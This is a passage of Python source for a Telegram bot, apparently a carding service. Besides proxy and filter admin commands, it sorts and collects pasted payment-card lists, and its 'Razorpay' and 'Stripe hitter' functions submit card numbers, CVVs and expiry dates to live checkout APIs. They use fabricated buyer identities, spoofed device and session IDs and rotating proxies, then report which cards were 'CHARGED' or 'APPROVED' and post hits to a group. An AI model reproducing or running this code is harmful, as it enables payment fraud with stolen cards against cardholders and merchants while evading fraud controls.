        return {"shopify_global": list(DEFAULT_PRICE_FILTERS)}
    try:
        async with aiofiles.open(PRICE_FILTERS_FILE, "r", encoding="utf-8") as f:
            data = json.loads(await f.read())
        return data if isinstance(data, dict) else {"shopify_global": list(DEFAULT_PRICE_FILTERS)}
    except Exception:
        return {"shopify_global": list(DEFAULT_PRICE_FILTERS)}

async def save_price_filters(data):
    async with aiofiles.open(PRICE_FILTERS_FILE, "w", encoding="utf-8") as f:
        await f.write(json.dumps(data, indent=2))

@bot.on(events.NewMessage(pattern=r'^/setfilter\s+(\S+)\s+(\d+(?:\.\d+)?)-(\d+(?:\.\d+)?)\s+(.+)$'))
async def set_price_filter_cmd(event):
    if not _is_owner_or_admin(event.sender_id):
        return
    gateway = event.pattern_match.group(1).strip().lower()
    min_v = float(event.pattern_match.group(2))
    max_v = float(event.pattern_match.group(3))
    name = event.pattern_match.group(4).strip().strip('"').strip("'")
    filters = await load_price_filters()
    filters.setdefault(gateway, []).append({"name": name, "min": min_v, "max": max_v})
    await save_price_filters(filters)
    await event.reply(premium_emoji(f"✅ <b>Filter Added:</b> <code>{name}</code> (<code>${min_v:.2f} - ${max_v:.2f}</code>)"), parse_mode="html")

@bot.on(events.NewMessage(pattern=r'^/listfilters(?:@\w+)?$'))
async def list_price_filters_cmd(event):
    if not _is_owner_or_admin(event.sender_id):
        return
    filters = await load_price_filters()
    lines = ["🔧 <b>PRICE FILTERS</b>"]
    for gw, flist in filters.items():
        lines.append(f"🛒 <b>{gw.upper()}</b>")
        for idx, item in enumerate(flist, 1):
            lines.append(f"  {idx}. <code>{item.get('name')}</code> (<code>{item.get('min', 0)}-{item.get('max', 0)}</code>)")
    await event.reply(premium_emoji("\n".join(lines)), parse_mode="html")

@bot.on(events.NewMessage(pattern=r'^/removefilter\s+(\S+)\s+(\d+)$'))
async def remove_price_filter_cmd(event):
    if not _is_owner_or_admin(event.sender_id):
        return
    gw = event.pattern_match.group(1).strip().lower()
    idx = int(event.pattern_match.group(2)) - 1
    filters = await load_price_filters()
    if gw not in filters or idx < 0 or idx >= len(filters[gw]):
        await event.reply(premium_emoji("❌ Invalid gateway or filter number."), parse_mode="html")
        return
    removed = filters[gw].pop(idx)
    await save_price_filters(filters)
    await event.reply(premium_emoji(f"🗑 <b>Filter Removed:</b> <code>{removed.get('name')}</code>"), parse_mode="html")

@bot.on(events.NewMessage(pattern=r'^/chkproxy\s+(\S+)'))
async def check_single_proxy_cmd(event):
    if not _is_any_admin(event.sender_id):
        return
    px = event.pattern_match.group(1).strip()
    msg = await event.reply(premium_emoji(f"🔄 Checking proxy: <code>{px}</code>..."), parse_mode="html")
    res = await test_proxy(px)
    if res.get("status") == "alive":
        await msg.edit(premium_emoji(f"✅ <b>PROXY ALIVE!</b> (<code>{res.get('ms', 0)}ms</code>)\n<code>{px}</code>"), parse_mode="html")
    else:
        await msg.edit(premium_emoji(f"❌ <b>PROXY DEAD!</b>\n<code>{px}</code>"), parse_mode="html")

@bot.on(events.NewMessage(pattern=r'^/rmproxy\s+(\S+)'))
async def remove_single_proxy_cmd(event):
    if not _is_any_admin(event.sender_id):
        return
    target = event.pattern_match.group(1).strip()
    cur = load_proxies()
    if target not in cur:
        await event.reply(premium_emoji(f"❌ Proxy not found: <code>{target}</code>"), parse_mode="html")
        return
    new_list = [p for p in cur if p != target]
    async with aiofiles.open(PROXY_FILE, "w", encoding="utf-8") as f:
        for p in new_list:
            await f.write(f"{p}\n")
    await event.reply(premium_emoji(f"✅ <b>Proxy Removed!</b> Remaining: <code>{len(new_list)}</code>"), parse_mode="html")

@bot.on(events.NewMessage(pattern=r'^/rmproxyindex\s+([0-9,\s]+)$'))
async def remove_proxy_by_index_cmd(event):
    if not _is_any_admin(event.sender_id):
        return
    raw_idx = event.pattern_match.group(1).strip()
    indices = {int(x.strip()) - 1 for x in raw_idx.split(",") if x.strip().isdigit()}
    cur = load_proxies()
    if not cur:
        await event.reply(premium_emoji("❌ proxy.txt is empty."), parse_mode="html")
        return
    removed = [p for i, p in enumerate(cur) if i in indices]
    kept = [p for i, p in enumerate(cur) if i not in indices]
    if not removed:
        await event.reply(premium_emoji("❌ Koi valid index nahi mila."), parse_mode="html")
        return
    async with aiofiles.open(PROXY_FILE, "w", encoding="utf-8") as f:
        for p in kept:
            await f.write(f"{p}\n")
    await event.reply(premium_emoji(f"✅ Removed <code>{len(removed)}</code> proxy(s). Remaining: <code>{len(kept)}</code>"), parse_mode="html")

@bot.on(events.NewMessage(pattern=r'^/clearproxy(?:@\w+)?$'))
async def clear_all_proxies_cmd(event):
    if not _is_any_admin(event.sender_id):
        return
    cur = load_proxies()
    if not cur:
        await event.reply(premium_emoji("❌ proxy.txt already empty hai."), parse_mode="html")
        return
    backup_fn = f"proxy_backup_{event.sender_id}_{int(time.time())}.txt"
    async with aiofiles.open(backup_fn, "w", encoding="utf-8") as f:
        for p in cur:
            await f.write(f"{p}\n")
    await event.reply(premium_emoji(f"📦 Backup of <code>{len(cur)}</code> proxies attached."), file=backup_fn, parse_mode="html")
    try:
        os.remove(backup_fn)
    except Exception:
        pass
    async with aiofiles.open(PROXY_FILE, "w", encoding="utf-8") as f:
        await f.write("")
    await event.reply(premium_emoji("✅ <b>All proxies cleared!</b>"), parse_mode="html")

@bot.on(events.NewMessage(pattern=r'^/getproxy(?:@\w+)?$'))
async def get_all_proxies_cmd(event):
    if not _is_any_admin(event.sender_id):
        return
    cur = load_proxies()
    if not cur:
        await event.reply(premium_emoji("❌ proxy.txt empty hai."), parse_mode="html")
        return
    if len(cur) <= 40:
        plist = "\n".join(f"{i+1}. <code>{p}</code>" for i, p in enumerate(cur))
        await event.reply(premium_emoji(f"📋 <b>Saved Proxies ({len(cur)}):</b>\n\n{plist}"), parse_mode="html")
    else:
        fn = f"proxies_{event.sender_id}_{int(time.time())}.txt"
        async with aiofiles.open(fn, "w", encoding="utf-8") as f:
            for p in cur:
                await f.write(f"{p}\n")
        await event.reply(premium_emoji(f"📋 <b>All Proxies ({len(cur)})</b>"), file=fn, parse_mode="html")
        try:
            os.remove(fn)
        except Exception:
            pass

@bot.on(events.NewMessage(pattern=r'^/bin\s+(\d{6,16})'))
async def bin_lookup_cmd(event):
    if not await gate_user_access(event, require_full_check=True):
        return
    bin_num = event.pattern_match.group(1).strip()[:6]
    msg = await event.reply(premium_emoji(f"🔄 Looking up BIN <code>{bin_num}</code>..."), parse_mode="html")
    brand, btype, level, bank, country, flag = await get_bin_info(bin_num)
    await msg.edit(
        premium_emoji(
            f"🔍 <b>BIN LOOKUP</b>\n"
            f"💳 <b>BIN:</b> <code>{bin_num}</code>\n"
            f"🏷️ <b>Brand:</b> <code>{brand}</code> | <b>Type:</b> <code>{btype}</code>\n"
            f"⭐ <b>Level:</b> <code>{level}</code>\n"
            f"🏦 <b>Bank:</b> <code>{bank}</code>\n"
            f"🌍 <b>Country:</b> <code>{country}</code> {flag}"
        ),
        parse_mode="html",
    )

@bot.on(events.NewMessage(pattern=r'^/clean(?:@\w+)?$'))
async def clean_cards_file_cmd(event):
    if not await gate_user_access(event, require_full_check=True):
        return
    user_id = event.sender_id
    if not (is_premium(user_id) or is_admin(user_id)):
        await event.reply(premium_emoji("❌ Premium / Admin only."), parse_mode="html")
        return
    if not event.reply_to_msg_id:
        await event.reply(premium_emoji("📄 Reply to a <code>.txt</code> file with <code>/clean</code>"), parse_mode="html")
        return
    rep = await event.get_reply_message()
    if not rep or not rep.file or not str(rep.file.name).endswith(".txt"):
        await event.reply(premium_emoji("❌ Sirf .txt file reply karo."), parse_mode="html")
        return
    status = await event.reply(premium_emoji("🔄 Cleaning cards file..."), parse_mode="html")
    fpath = await rep.download_media()
    try:
        async with aiofiles.open(fpath, "r", encoding="utf-8", errors="ignore") as f:
            content = await f.read()
    finally:
        try:
            os.remove(fpath)
        except Exception:
            pass
    cards = list(dict.fromkeys(extract_cc(content)))
    if not cards:
        await status.edit(premium_emoji("❌ File mein koi valid CC format nahi mila."), parse_mode="html")
        return
    now = datetime.now()
    valid, expired = [], []
    for c in cards:
        parts = c.split("|")
        y = int(parts[2]) if len(parts[2]) == 4 else 2000 + int(parts[2])
        m = int(parts[1])
        if y < now.year or (y == now.year and m < now.month):
            expired.append(c)
        else:
            valid.append(c)
    ts = datetime.now().strftime("%Y%m%d_%H%M%S")
    if valid:
        vfile = f"valid_cards_{user_id}_{ts}.txt"
        async with aiofiles.open(vfile, "w", encoding="utf-8") as f:
            await f.write("\n".join(valid) + "\n")
        await bot.send_message(user_id, premium_emoji(f"✅ <b>Valid Cards:</b> <code>{len(valid)}</code>"), file=vfile, parse_mode="html")
        try:
            os.remove(vfile)
        except Exception:
            pass
    if expired:
        efile = f"expired_cards_{user_id}_{ts}.txt"
        async with aiofiles.open(efile, "w", encoding="utf-8") as f:
            await f.write("\n".join(expired) + "\n")
        await bot.send_message(user_id, premium_emoji(f"⏰ <b>Expired Cards:</b> <code>{len(expired)}</code>"), file=efile, parse_mode="html")
        try:
            os.remove(efile)
        except Exception:
            pass
    await status.edit(premium_emoji(f"✅ <b>Clean Done!</b> Valid: <code>{len(valid)}</code> | Expired: <code>{len(expired)}</code>"), parse_mode="html")

@bot.on(events.NewMessage(pattern=r'^/collect(?:@\w+)?$'))
async def start_collect_cmd(event):
    if not await gate_user_access(event, require_full_check=True):
        return
    uid = event.sender_id
    if not (is_premium(uid) or is_admin(uid)):
        await event.reply(premium_emoji("❌ Premium / Admin only."), parse_mode="html")
        return
    COLLECT_DATA[uid] = {"cards": [], "expire": datetime.now() + timedelta(minutes=10)}
    btns = [[Button.inline("✅ Export Collected", b"collect_export"), Button.inline("❌ Cancel", b"collect_cancel")]]
    await event.reply(premium_emoji("📥 <b>Collect Mode ON!</b> Apne CC messages bhejo (10 min)."), buttons=btns, parse_mode="html")

@bot.on(events.CallbackQuery(data=b"collect_export"))
async def collect_export_cb(event):
    uid = event.sender_id
    rec = COLLECT_DATA.pop(uid, None)
    if not rec or not rec.get("cards"):
        await event.answer("❌ Koi cards collect nahi hue!", alert=True)
        return
    uniq = list(dict.fromkeys(rec["cards"]))
    fn = f"collected_{uid}_{int(time.time())}.txt"
    async with aiofiles.open(fn, "w", encoding="utf-8") as f:
        await f.write("\n".join(uniq) + "\n")
    await event.answer(f"✅ Exporting {len(uniq)} cards!", alert=False)
    await bot.send_message(uid, premium_emoji(f"📥 <b>Collected Unique Cards:</b> <code>{len(uniq)}</code>"), file=fn, parse_mode="html")
    try:
        os.remove(fn)
    except Exception:
        pass

@bot.on(events.CallbackQuery(data=b"collect_cancel"))
async def collect_cancel_cb(event):
    COLLECT_DATA.pop(event.sender_id, None)
    await event.answer("❌ Cancelled", alert=False)
    await event.edit(premium_emoji("❌ <b>Collect mode cancelled.</b>"), parse_mode="html")

@bot.on(events.NewMessage(func=lambda e: e.sender_id in COLLECT_DATA and not (e.message.text or "").startswith("/")))
async def collect_listener(event):
    uid = event.sender_id
    rec = COLLECT_DATA.get(uid)
    if not rec:
        return
    if datetime.now() > rec["expire"]:
        COLLECT_DATA.pop(uid, None)
        return
    found = extract_cc(event.message.text or "")
    if found:
        rec["cards"].extend(found)
        await event.reply(premium_emoji(f"➕ Collected <code>{len(found)}</code> cards (Total: <code>{len(rec['cards'])}</code>)."), parse_mode="html")

_RZP_BASE62 = "0123456789abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ"
_RZP_FNAMES = ["Aarav", "Vivaan", "Aditya", "Vihaan", "Arjun", "Rohan", "Karan", "Rahul", "Vikram", "Sanjay"]
_RZP_LNAMES = ["Sharma", "Patel", "Singh", "Verma", "Gupta", "Reddy", "Kumar", "Joshi", "Mehta", "Nair"]
_RZP_STREETS = ["MG Road", "Park Street", "Linking Road", "Banjara Hills", "Civil Lines", "Connaught Place"]
_RZP_CITIES = [("Mumbai", "400001"), ("Delhi", "110001"), ("Bangalore", "560001"), ("Pune", "411001")]

async def _rzp_check_async(site_url: str, proxy_str: str | None, cc: str) -> str:
    parts = cc.split("|")
    cc_num, mm, yy, cvv = parts[0], parts[1].zfill(2), parts[2][-2:], parts[3]
    name = f"{random.choice(_RZP_FNAMES)} {random.choice(_RZP_LNAMES)}"
    phone = "+91" + str(random.choice([6, 7, 8, 9])) + "".join(str(random.randint(0, 9)) for _ in range(9))
    email = name.lower().replace(" ", ".") + str(random.randint(10, 99)) + "@gmail.com"
    city, pin = random.choice(_RZP_CITIES)
    address = f"{random.randint(10, 999)} {random.choice(_RZP_STREETS)}, {city}-{pin}"
    pan = "".join(random.choices(_std_string.ascii_uppercase, k=5)) + "".join(random.choices(_std_string.digits, k=4)) + random.choice(_std_string.ascii_uppercase)

    h = _std_hashlib.sha1(secrets.token_bytes(16)).hexdigest()
    ts = str(int(time.time() * 1000))
    rnd = str(random.randrange(10**8)).zfill(8)
    rzp_device_id = f"1.{h}.{ts}.{rnd}"
    rzp_unified_session_id = "".join(secrets.choice(_RZP_BASE62) for _ in range(14))
    page_origin = _urlparse(site_url).scheme + "://" + (_urlparse(site_url).hostname or "pages.razorpay.com")
    px_u = _normalize_proxy_url(proxy_str) if proxy_str else None
    ua = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"

    timeout = aiohttp.ClientTimeout(total=25, connect=10)
    jar = aiohttp.CookieJar(unsafe=True)
    async with aiohttp.ClientSession(timeout=timeout, cookie_jar=jar) as session:
        try:
            async with session.get("https://checkout.razorpay.com/v1/checkout.js", proxy=px_u, ssl=False) as js_r:
                js = await js_r.text(errors="ignore")
            m_b = re.search(r'g="([a-f0-9]{40})"', js)
            m_v = re.search(r'build_v1:"([a-f0-9]{40})"', js)
            BUILD = m_b.group(1) if m_b else "afa3662e035e66c495f2ddc21c6f030530870f53"
            BUILD_V1 = m_v.group(1) if m_v else "da4ee3f43a28ad81dba8ed06daf899a4520c691f"
        except Exception:
            BUILD = "afa3662e035e66c495f2ddc21c6f030530870f53"
            BUILD_V1 = "da4ee3f43a28ad81dba8ed06daf899a4520c691f"

        async with session.get(site_url, headers={"Accept": "text/html,*/*", "User-Agent": ua}, proxy=px_u, ssl=False) as r:
            page_html = await r.text(errors="ignore")

        m = re.search(r"var data = ({.*?});", page_html, re.DOTALL)
        if not m:
            return "Razorpay page data not found"
        init_data = json.loads(m.group(1))
        if "error_code" in init_data:
            return str(init_data.get("message", "Razorpay page error"))[:160]

        kyid = init_data["key_id"]
        plink = init_data["payment_link"]["id"]
        ppid = init_data["payment_link"]["payment_page_items"][0]["id"]
        klh = init_data.get("keyless_header", "")
        try:
            item_amt = init_data["payment_link"]["payment_page_items"][0].get("item", {}).get("amount")
            amo = int(item_amt) if item_amt else int(init_data["payment_link"].get("min_amount_value", 100))
        except Exception:
            amo = 100
        if amo < 1:
            amo = 100

        h_order = {
            "Accept": "application/json, text/plain, */*",
            "Content-Type": "application/json",
            "Origin": page_origin,
            "Referer": page_origin + "/",
            "User-Agent": ua,
        }
        async with session.post(
            f"https://api.razorpay.com/v1/payment_pages/{plink}/order",
            headers=h_order,
            json={"notes": {"comment": "", "name": name}, "line_items": [{"payment_page_item_id": ppid, "amount": amo}]},
            proxy=px_u,
            ssl=False,
        ) as resp_o:
            od = await resp_o.json(content_type=None)

        if not isinstance(od, dict) or "error" in od:
            return str((od or {}).get("error", {}).get("description", "Order failed"))[:160]
        order_id = od["order"]["id"]
        checkout_id = order_id.split("_")[1]

        async with session.get(
            "https://api.razorpay.com/v1/checkout/public",
            params={
                "traffic_env": "canary", "build": BUILD, "build_v1": BUILD_V1,
                "checkout_v2": "1", "new_session": "1", "keyless_header": klh,
                "rzp_device_id": rzp_device_id, "unified_session_id": rzp_unified_session_id,
            },
            headers={"Accept": "text/html,*/*", "Referer": page_origin + "/", "User-Agent": ua},
            proxy=px_u,
            ssl=False,
        ) as r_pub:
            pub_html = await r_pub.text(errors="ignore")

        m_st = re.search(r'window.session_token="([^"]+)"', pub_html)
        sessid = m_st.group(1) if m_st else ""
        if not sessid:
            return "session_token not found"

        token_b64 = base64.b64encode(json.dumps([
            {"name": "sardine", "metadata": {"session_id": checkout_id}},
            {"name": "stripe_radar", "metadata": {"session_id": "rse_" + "".join(secrets.choice(_std_string.ascii_letters + _std_string.digits) for _ in range(22))}},
        ], separators=(",", ":")).encode()).decode()

        h_create = {
            "Accept": "*/*",
            "Content-type": "application/x-www-form-urlencoded",
            "Origin": "https://api.razorpay.com",
            "Referer": f"https://api.razorpay.com/v1/checkout/public?traffic_env=canary&build={BUILD}&build_v1={BUILD_V1}&checkout_v2=1&new_session=1&unified_session_id={rzp_unified_session_id}&session_token={sessid}",
            "User-Agent": ua,
            "x-session-token": sessid,
        }
        data_create = {
            "user_risk_providers_token": token_b64,
            "notes[comment]": "", "notes[email]": email, "notes[phone]": phone[3:],
            "notes[full_name_of_the_donor]": name, "notes[full_address_of_the_donor]": address, "notes[pan_number]": pan,
            "payment_link_id": plink, "key_id": kyid, "contact": phone, "email": email, "currency": "INR",
            "_[integration]": "payment_pages", "_[checkout_id]": checkout_id, "_[device.id]": rzp_device_id,
            "_[library]": "checkoutjs", "_[platform]": "browser", "_[os]": "windows",
            "_[referer]": site_url, "_[shield][fhash]": h, "_[shield][tz]": "330",
            "_[device_id]": rzp_device_id, "_[build]": BUILD, "_[request_index]": "1",
            "amount": amo, "order_id": order_id, "method": "card",
            "card[number]": cc_num, "card[cvv]": cvv, "card[name]": name, "card[expiry_month]": mm, "card[expiry_year]": yy,
            "save": "0",
        }
        async with session.post(
            "https://api.razorpay.com/v1/standard_checkout/payments/create/ajax",
            params={"x_entity_id": order_id, "session_token": sessid, "keyless_header": klh},
            headers=h_create,
            data=data_create,
            proxy=px_u,
            ssl=False,
        ) as r_final:
            txt = await r_final.text(errors="ignore")

        try:
            j = json.loads(txt)
            if isinstance(j, dict) and "error" in j:
                return str(j["error"].get("description", txt))[:180]
            if isinstance(j, dict) and "payment_id" in j:
                return f"CHARGED / payment_id: {j['payment_id']} | redirect: {str(j.get('redirect')).lower()}"
        except Exception:
            pass
        return txt[:180]

@bot.on(events.NewMessage(pattern=r'^/rzp(?:\s+([\s\S]+))?$'))
async def razorpay_check_cmd(event):
    if not await gate_user_access(event, require_full_check=True):
        return
    user_id = event.sender_id
    if not (is_premium(user_id) or is_admin(user_id)):
        await event.reply(premium_emoji("❌ Premium / Admin only."), parse_mode="html")
        return
    raw_arg = (event.pattern_match.group(1) or "").strip()
    cards = extract_cc(raw_arg)
    url_m = re.search(r'(https?://\S+)', raw_arg)
    if not cards or not url_m:
        await event.reply(premium_emoji("❌ <b>Usage:</b> <code>/rzp https://pages.razorpay.com/pl_xxxx 4111111111111111|12|2028|123</code>"), parse_mode="html")
        return
    card = cards[0]
    rzp_url = url_m.group(1).strip()
    proxies = load_proxies()
    px = random.choice(proxies) if proxies else None
    msg = await event.reply(premium_emoji(f"⚡ <b>Checking Razorpay...</b>\n<code>{card}</code>"), parse_mode="html")
    t0 = time.monotonic()
    try:
        resp_txt = await _rzp_check_async(rzp_url, px, card)
    except Exception as e:
        resp_txt = str(e)[:150]
    elapsed = time.monotonic() - t0
    is_hit = "payment_id:" in resp_txt.lower() or "charged" in resp_txt.lower()
    st_label = "Charged" if is_hit else "Dead"
    res_obj = {"status": st_label, "message": resp_txt, "card": card, "gateway": "RAZORPAY", "price": "1.00 INR"}
    try:
        sender = await event.get_sender()
        fname = sender.first_name or "User"
    except Exception:
        fname = "User"
    formatted = await _format_hit_card(user_id, res_obj, st_label, fname, elapsed_sec=elapsed, mask_card=False)
    await msg.edit(premium_emoji(formatted), parse_mode="html")
    if is_hit:
        await send_realtime_hit_group(user_id, res_obj, st_label, fname, elapsed_sec=elapsed)

STRIPE_API_EXTRACT = "https://rylax.pro/bot.js/process"
STRIPE_UA_POOL = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36",
]
WHOP_UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36"
_STATE_ZIPS = {"NY": "10001", "CA": "90210", "TX": "75001", "FL": "33101", "IL": "60601"}
_STATE_CITY = {"NY": "New York", "CA": "Los Angeles", "TX": "Dallas", "FL": "Miami", "IL": "Chicago"}

def _hitter_proxy_url():
    px_list = load_proxies()
    if not px_list:
        return None
    raw = random.choice(px_list).strip()
    if not raw or raw.startswith("#"):
        return None
    if raw.startswith(("http://", "https://", "socks4://", "socks5://")):
        return raw
    parsed = parse_proxy_entry(raw)
    return parsed["url"] if parsed else f"http://{raw}"

def _stripe_fresh_session():
    b = secrets.token_hex(16)
    return {
        "guid": b[:8] + b[8:16] + "b",
        "muid": b[16:24] + b[24:32] + "b",
        "sid": b[32:40] + b[40:48] + "b",
        "client_session_id": f"{secrets.token_hex(4)}-{secrets.token_hex(2)}-{secrets.token_hex(2)}-{secrets.token_hex(2)}-{secrets.token_hex(6)}",
        "checkout_config_id": f"{secrets.token_hex(4)}-{secrets.token_hex(2)}-{secrets.token_hex(2)}-{secrets.token_hex(2)}-{secrets.token_hex(6)}",
    }

def _stripe_headers():
    return {
        "Sec-Ch-Ua-Platform": '"Windows"',
        "User-Agent": random.choice(STRIPE_UA_POOL),
        "Accept": "application/json",
        "Sec-Ch-Ua": '"Google Chrome";v="143", "Chromium";v="143", "Not A(Brand";v="24"',
        "Content-Type": "application/x-www-form-urlencoded",
        "Origin": "https://checkout.stripe.com",
        "Referer": "https://checkout.stripe.com/",
    }

async def stripe_extract_from_api(session, url, proxy_url=None):
    try:
        api_url = f"{STRIPE_API_EXTRACT}?url={_url_quote(url, safe='')}&cc=dummy"
        async with session.get(api_url, headers={"User-Agent": random.choice(STRIPE_UA_POOL)}, proxy=proxy_url, timeout=aiohttp.ClientTimeout(total=25)) as r:
            if r.status != 200:
                return None, None, None
            d = await r.json(content_type=None)
        if not isinstance(d, dict) or not d.get("success"):
            return None, None, None
        co = d.get("checkout_data") or {}
        return co.get("pk_live"), co.get("cs_live"), (str(co["amount"]) if "amount" in co else None)
    except Exception:
        return None, None, None

async def stripe_manual_extract(session, url, proxy_url=None):
    m = re.search(r"cs_(live|test)_([a-zA-Z0-9_]+)", url)
    if not m:
        return None, None, None
    cs = m.group(0)
    pk = amt = None
    try:
        async with session.get(url, headers={"User-Agent": random.choice(STRIPE_UA_POOL)}, proxy=proxy_url, timeout=aiohttp.ClientTimeout(total=15)) as r:
            if r.status != 200:
                return None, cs, None
            content = await r.text()
        for p in [r"(pk_live_[a-zA-Z0-9_]{40,150})", r"(pk_test_[a-zA-Z0-9_]{40,150})"]:
            mm = re.search(p, content)
            if mm:
                pk = mm.group(1)
                break
        for p in [r'"amount":\s*(\d+)', r'"total":\s*(\d+)', r'amount:\s*(\d+)']:
            mm = re.search(p, content)
            if mm and mm.group(1).isdigit():
                amt = mm.group(1)
                break
    except Exception:
        pass
    return pk, cs, amt

async def stripe_request_1(session, pk, cs, cc, proxy_url=None):
    s = _stripe_fresh_session()
    h = _stripe_headers()
    em = f"user{int(time.time())}{secrets.token_hex(3)}@example.com"
    nm = f"Test Customer {secrets.token_hex(4)}"
    dp = [
        "type=card",
        f'card%5Bnumber%5D={cc["number"]}',
        f'card%5Bcvc%5D={cc["cvc"]}',
        f'card%5Bexp_month%5D={cc["exp_month"]}',
        f'card%5Bexp_year%5D={cc["exp_year"][-2:]}',
        f"billing_details%5Bname%5D={_url_quote(nm)}",
        f"billing_details%5Bemail%5D={_url_quote(em)}",
        "billing_details%5Baddress%5D%5Bcountry%5D=US",
        f'guid={s["guid"]}', f'muid={s["muid"]}', f'sid={s["sid"]}', f"key={pk}",
        f'client_attribution_metadata%5Bclient_session_id%5D={s["client_session_id"]}',
        f"client_attribution_metadata%5Bcheckout_session_id%5D={cs}",
        f'client_attribution_metadata%5Bcheckout_config_id%5D={s["checkout_config_id"]}',
    ]
    try:
        async with session.post("https://api.stripe.com/v1/payment_methods", headers=h, data="&".join(dp), proxy=proxy_url, timeout=aiohttp.ClientTimeout(total=25)) as r:
            rj = await r.json(content_type=None)
        if isinstance(rj, dict) and str(rj.get("id", "")).startswith("pm_"):
            return True, rj, ""
        err = (rj.get("error") or {}).get("message", "No pm") if isinstance(rj, dict) else "Bad"
        return False, rj if isinstance(rj, dict) else {}, err
    except Exception as e:
        return False, {"error": {"message": str(e)}}, str(e)

async def stripe_request_2(session, pk, cs, pm_id, amount, proxy_url=None):
    s = _stripe_fresh_session()
    h = _stripe_headers()
    dp = [
        "eid=NA", f"payment_method={pm_id}", f"expected_amount={amount}",
        "expected_payment_method_type=card",
        f'guid={s["guid"]}', f'muid={s["muid"]}', f'sid={s["sid"]}', f"key={pk}",
        f'client_attribution_metadata%5Bclient_session_id%5D={s["client_session_id"]}',
        f"client_attribution_metadata%5Bcheckout_session_id%5D={cs}",
        f'client_attribution_metadata%5Bcheckout_config_id%5D={s["checkout_config_id"]}',
    ]
    try:
        async with session.post(f"https://api.stripe.com/v1/payment_pages/{cs}/confirm", headers=h, data="&".join(dp), proxy=proxy_url, timeout=aiohttp.ClientTimeout(total=25)) as r:
            rj = await r.json(content_type=None)
        if not isinstance(rj, dict):
            return False, {}, "Bad"
        st = rj.get("status")
        if st in ("succeeded", "requires_action", "processing", "requires_capture"):
            return True, rj, st
        if "error" in rj:
            return False, rj, rj["error"].get("message", "Error")
        return False, rj, f"Unknown: {st}"
    except Exception as e:
        return False, {"error": {"message": str(e)}}, str(e)

async def stripe_check_card(session, card, pk, cs, amount, proxy_url=None):
    p = card.split("|")
    if len(p) < 4:
        return {"status": "Declined", "message": "Invalid card", "card": card}
    cc = {
        "number": p[0],
        "exp_month": p[1].zfill(2),
        "exp_year": "20" + p[2] if len(p[2]) == 2 else p[2],
        "cvc": p[3],
    }
    ok1, r1, m1 = await stripe_request_1(session, pk, cs, cc, proxy_url)
    if not ok1:
        return {"status": "Declined", "message": f"PM: {m1}", "card": card}
    pm = r1.get("id")
    ok2, r2, m2 = await stripe_request_2(session, pk, cs, pm, amount, proxy_url)
    if ok2:
        st = r2.get("status", "")
        if st == "succeeded":
            return {"status": "Charged", "message": "Charged", "card": card, "amount": amount}
        if st == "requires_action":
            return {"status": "Approved", "message": "3DS required", "card": card, "amount": amount}
        if st == "processing":
            return {"status": "Charged", "message": "Processing", "card": card, "amount": amount}
        return {"status": "Approved", "message": st, "card": card, "amount": amount}
    return {"status": "Declined", "message": m2, "card": card}

@bot.on(events.NewMessage(pattern=r'^/st(?:@\w+)?(?:\s|$)'))
async def stripe_hitter_cmd(event):
    user_id = event.sender_id
    save_user(user_id)
    if not await gate_user_access(event, require_full_check=True):
        return
    if not (is_admin(user_id) or is_premium(user_id)):
        await event.reply(premium_emoji("❌ <b>/st Stripe Hitter sirf Premium / Admin / Owner ke liye hai.</b>"), parse_mode="html")
        return
    parts = (event.message.text or "").split()
    url = parts[1].strip() if (len(parts) >= 2 and parts[1].startswith("http")) else None
    raw_cc = " ".join(parts[2:] if url else parts[1:])
    if not url:
        await event.reply(premium_emoji("⚠️ <b>Usage:</b> <code>/st https://checkout.stripe.com/... 4111111111111111|12|2028|123</code>"), parse_mode="html")
        return
    cards = extract_cc(raw_cc)[: (50 if is_admin(user_id) else 15)]
    if not cards:
        await event.reply(premium_emoji("❌ <b>Koi valid card nahi mila.</b>"), parse_mode="html")
        return
    px_url = _hitter_proxy_url()
    status_msg = await event.reply(premium_emoji(f"⚡ <b>STRIPE HITTER</b> — Checking <code>{len(cards)}</code> card(s)..."), parse_mode="html")
    async with aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=40)) as session:
        pk, cs, amount = await stripe_extract_from_api(session, url, px_url)
        if not (pk and cs):
            pk2, cs2, amt2 = await stripe_manual_extract(session, url, px_url)
            pk, cs, amount = pk or pk2, cs or cs2, amount or amt2
        if not (pk and cs):
            await status_msg.edit(premium_emoji("❌ <b>Stripe checkout session (pk/cs) extract nahi ho saka.</b>"), parse_mode="html")
            return
        amount = amount or "100"
        amount_usd = int(amount) / 100 if str(amount).isdigit() else 0.0
        cg = ap = dc = 0
        out_lines = []
        for card in cards:
            res = await stripe_check_card(session, card, pk, cs, amount, _hitter_proxy_url() or px_url)
            update_daily_usage(user_id, 1)
            st_val, msg_val = res.get("status", "Declined"), res.get("message", "Declined")
            if st_val == "Charged":
                cg += 1
                out_lines.append(f"💎 <b>CHARGED</b> (<code>${amount_usd:.2f}</code>): <code>{card}</code> — <code>{msg_val}</code>")
            elif st_val == "Approved":
                ap += 1
                out_lines.append(f"✅ <b>APPROVED</b> (<code>${amount_usd:.2f}</code>): <code>{card}</code> — <code>{msg_val}</code>")
            else:
                dc += 1
                out_lines.append(f"❌ <b>DECLINED</b>: <code>{card}</code> — <code>{msg_val}</code>")
        await status_msg.edit(
            premium_emoji(
                f"💳 <b>STRIPE HITTER DONE</b>\n"
                f"💰 <b>Amount:</b> <code>${amount_usd:.2f}</code> | 💎 <code>{cg}</code> | ✅ <code>{ap}</code> | ❌ <code>{dc}</code>\n"
                + "\n".join(out_lines[:20])
            ),
            parse_mode="html",
        )

def _whop_extract(html_text, url=""):
    plan_id = account_id = None
    if url:
        for part in _urlparse(url).path.strip("/").split("/"):
            if part.startswith("plan_"):
                plan_id = part
                break
    if not plan_id:
